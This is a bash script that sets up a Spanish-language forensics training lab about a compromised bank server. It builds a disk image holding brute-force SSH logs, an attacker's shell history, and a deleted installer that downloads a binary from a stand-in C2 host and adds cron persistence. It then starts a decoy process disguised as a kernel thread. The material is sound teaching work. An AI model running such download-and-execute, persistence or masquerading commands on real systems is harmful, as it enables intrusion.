#!/usr/bin/env bash
# Estado inicial del laboratorio «Evidencias del servidor de banca» (AFI01).
#
# El contenedor hace de srv-banca-02, un servidor comprometido que sigue
# encendido: un proceso malicioso que se hace pasar por un hilo del núcleo
# escucha en el puerto 31337 y su binario ya se ha borrado del disco (solo
# queda en memoria, en /proc/<pid>/exe).
#
# En /evidencias/entrada está la imagen de su disco que entregó el técnico
# de guardia (ext4 construida aquí con mke2fs -d y fechas fijas con debugfs):
#  - /var/log/auth.log con fuerza bruta por SSH y el acceso que tuvo éxito;
#  - historial del usuario comprometido;
#  - persistencia en /etc/cron.d;
#  - el instalador del atacante, BORRADO (recuperable con fls/icat), que es
#    el único sitio donde aparece el servidor de mando y control.
#
# Las huellas que necesitan las comprobaciones se guardan en
# /var/log/lab-afi01 (cf_reset_base borra /var/log/lab-*).
set -euo pipefail
source /labs/_common/base.sh
cf_reset_base

ESTADO=/var/log/lab-afi01
install -d -m 700 "$ESTADO"
ENTRADA=/evidencias/entrada
install -d -m 755 /evidencias "$ENTRADA"

ST="$(mktemp -d)"
trap 'rm -rf "$ST"' EXIT
mkdir -p "$ST"/{etc/cron.d,etc/ssh,home/soporte,home/admin,tmp/.x,var/log,var/www/html,root}

# --- Contenido del disco --------------------------------------------------------
cat > "$ST/etc/hostname" <<'X'
srv-banca-02
X
cat > "$ST/etc/passwd" <<'X'
root:x:0:0:root:/root:/bin/bash
admin:x:1000:1000:Administración de sistemas:/home/admin:/bin/bash
soporte:x:1001:1001:Soporte externo (proveedor):/home/soporte:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
X
cat > "$ST/etc/ssh/sshd_config" <<'X'
Port 22
PermitRootLogin no
PasswordAuthentication yes
X
cat > "$ST/var/www/html/index.html" <<'X'
<h1>Banca en línea · servicio de consulta de saldos</h1>
X

python3 - "$ST/var/log/auth.log" <<'X'
import sys, datetime as dt
L = []
def lg(t, msg, pid):
    L.append(f"{t.strftime('%b %e %H:%M:%S')} srv-banca-02 sshd[{pid}]: {msg}")
d = dt.datetime(2026, 12, 8, 8, 30, 12)
lg(d, "Accepted publickey for admin from 10.20.0.5 port 50122 ssh2: ED25519 SHA256:q2Nf0bQ1", 801)
lg(d + dt.timedelta(minutes=47), "Disconnected from user admin 10.20.0.5 port 50122", 801)
d = dt.datetime(2026, 12, 9, 1, 12, 40)
for i in range(4):
    lg(d + dt.timedelta(seconds=9 * i), f"Failed password for invalid user oracle from 203.0.113.99 port {40100 + i} ssh2", 1200 + i)
d = dt.datetime(2026, 12, 9, 2, 51, 3)
pid, n = 1310, 0
users = ["root", "admin", "test", "soporte", "backup", "soporte"]
while d < dt.datetime(2026, 12, 9, 3, 5, 38):
    u = users[n % len(users)]
    inv = "invalid user " if u in ("test", "backup") else ""
    lg(d, f"Failed password for {inv}{u} from 198.51.100.23 port {41000 + n} ssh2", pid + n)
    n += 1
    d += dt.timedelta(seconds=7)
lg(dt.datetime(2026, 12, 9, 3, 5, 38), f"Failed password for soporte from 198.51.100.23 port {41000 + n} ssh2", pid + n)
lg(dt.datetime(2026, 12, 9, 3, 5, 41), "Accepted password for soporte from 198.51.100.23 port 51122 ssh2", 1544)
lg(dt.datetime(2026, 12, 9, 3, 5, 41), "pam_unix(sshd:session): session opened for user soporte(uid=1001) by (uid=0)", 1544)
lg(dt.datetime(2026, 12, 9, 3, 6, 2), "pam_unix(sudo:auth): authentication failure; logname=soporte uid=1001 euid=0 tty=/dev/pts/0 ruser=soporte rhost=  user=soporte", 1561)
lg(dt.datetime(2026, 12, 9, 3, 22, 30), "Disconnected from user soporte 198.51.100.23 port 51122", 1544)
open(sys.argv[1], "w").write("\n".join(L) + "\n")
X

cat > "$ST/home/soporte/.bash_history" <<'X'
id
uname -a
sudo -l
cat /etc/crontab
cd /tmp
mkdir .x
cd .x
wget -q http://198.51.100.23:8080/instalar.sh
sh instalar.sh
ls -la
rm instalar.sh
exit
X
cat > "$ST/home/admin/.bash_history" <<'X'
sudo apt update
sudo systemctl status nginx
df -h
X
# Instalador del atacante: se borra después de crear la imagen.
cat > "$ST/tmp/.x/instalar.sh" <<'X'
#!/bin/sh
# kw installer v2
C2=203.0.113.47
PORT=31337
wget -q "http://$C2/k" -O /tmp/.x/kworkerd && chmod +x /tmp/.x/kworkerd
echo "*/10 * * * * root /tmp/.x/kworkerd -p $PORT" > /etc/cron.d/kworkerd
nohup /tmp/.x/kworkerd -p $PORT >/dev/null 2>&1 &
X
cp /usr/bin/true "$ST/tmp/.x/kworkerd"; chmod 755 "$ST/tmp/.x/kworkerd"
cat > "$ST/etc/cron.d/kworkerd" <<'X'
*/10 * * * * root /tmp/.x/kworkerd -p 31337
X
sha256sum < "$ST/tmp/.x/instalar.sh" | cut -d' ' -f1 > "$ESTADO/instalar.sha256"

IMG="$ENTRADA/disco-srv.img"
mke2fs -q -t ext4 -L srv-banca-02 -U 3f1c2a9e-5b7d-4e21-9a0c-6d8e4b2f1a77 \
  -E root_owner=0:0 -d "$ST" "$IMG" 16M >/dev/null
chown -R 0:0 "$ST"

# Fechas fijas (UTC): primero todo con la fecha de instalación y después los
# ficheros del incidente con la suya.
TZ=UTC
{
  (cd "$ST" && find . -mindepth 1 | sed 's#^\.##') | while read -r p; do
    for f in atime mtime ctime crtime; do echo "sif $p $f 20261102091400"; done
  done
  for f in atime mtime ctime crtime; do echo "sif / $f 20261102091400"; echo "sif /lost+found $f 20261102091400"; done
  for p in /home/soporte /home/soporte/.bash_history /home/admin /home/admin/.bash_history; do
    echo "sif $p uid $([[ $p == /home/admin* ]] && echo 1000 || echo 1001)"
    echo "sif $p gid $([[ $p == /home/admin* ]] && echo 1000 || echo 1001)"
  done
  echo "sif /var/log/auth.log mtime 20261209032230"
  echo "sif /var/log/auth.log ctime 20261209032230"
  for f in mtime ctime; do echo "sif /home/admin/.bash_history $f 20261208091702"; done
  for f in mtime ctime; do echo "sif /home/soporte/.bash_history $f 20261209032210"; done
  for f in crtime mtime ctime atime; do echo "sif /tmp/.x $f 20261209030709"; done
  for f in mtime ctime; do echo "sif /tmp/.x $f 20261209032155"; done
  for f in crtime mtime ctime atime; do echo "sif /tmp/.x/instalar.sh $f 20261209030712"; done
  for f in crtime mtime ctime atime; do echo "sif /tmp/.x/kworkerd $f 20261209030730"; done
  for f in crtime mtime ctime atime; do echo "sif /etc/cron.d/kworkerd $f 20261209030802"; done
  for f in mtime ctime; do echo "sif /etc/cron.d $f 20261209030802"; done
  for p in /tmp/.x /tmp/.x/instalar.sh /tmp/.x/kworkerd; do echo "sif $p uid 1001"; echo "sif $p gid 1001"; done
} > "$ST.cmds"
debugfs -w -f "$ST.cmds" "$IMG" >/dev/null 2>&1
rm -f "$ST.cmds"
INO="$(debugfs -R 'stat /tmp/.x/instalar.sh' "$IMG" 2>/dev/null | sed -n 's/^Inode: \([0-9]*\).*/\1/p')"
debugfs -w -f - "$IMG" >/dev/null 2>&1 <<X
rm /tmp/.x/instalar.sh
sif <$INO> dtime 20261209032155
X
unset TZ

chmod 444 "$IMG"
sha256sum < "$IMG" | cut -d' ' -f1 > "$ESTADO/original.sha256"
cat > "$ENTRADA/etiqueta.txt" <<'X'
EVIDENCIA EV-002
Descripción: disco SATA de 500 GB, Seagate ST500DM009, extraído de srv-banca-02 (imagen de la partición raíz)
Número de serie: Z9A1K7QX
Recogida: 2026-12-11 08:40 UTC, CPD de la entidad (Madrid), por el técnico de guardia J. Ortega
Estado: precintado (precinto n.º 004517)
X

# --- El proceso malicioso, vivo en memoria -------------------------------------
install -d -m 755 /tmp/.x
cp "$(readlink -f /usr/bin/python3)" /tmp/.x/kworkerd
sha256sum < /tmp/.x/kworkerd | cut -d' ' -f1 > "$ESTADO/binario.sha256"
setsid -f bash -c 'exec -a "[kworkerd/0:1]" /tmp/.x/kworkerd -c "
import socket, time
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((\"0.0.0.0\", 31337)); s.listen(5)
while True:
    try:
        c, _ = s.accept(); c.close()
    except Exception:
        time.sleep(1)
"' </dev/null >/dev/null 2>&1
cf_wait_port 31337
rm -f /tmp/.x/kworkerd

install -d -m 700 /root/caso
cat > /root/LEEME.txt <<'X'
CASO 2026-117 · Entidad financiera · srv-banca-02

Estás conectado al servidor srv-banca-02, que SIGUE ENCENDIDO. La entidad
quiere apagarlo en cuanto termines la adquisición en vivo.

Material:
  /evidencias/entrada/disco-srv.img   imagen de su disco (no la modifiques)
  /evidencias/entrada/etiqueta.txt    etiqueta de la evidencia

Trabaja en /root/caso:
  volatil/      datos volátiles del sistema vivo
  evidencias/   copia forense y sus huellas
  custodia.txt  hoja de cadena de custodia
  analisis/     ficheros recuperados y línea temporal
  informe.txt   informe final

Herramientas: ps, ss, sha256sum, dd, The Sleuth Kit (fls, icat, istat,
mactime), debugfs, strings, file, grep.
X
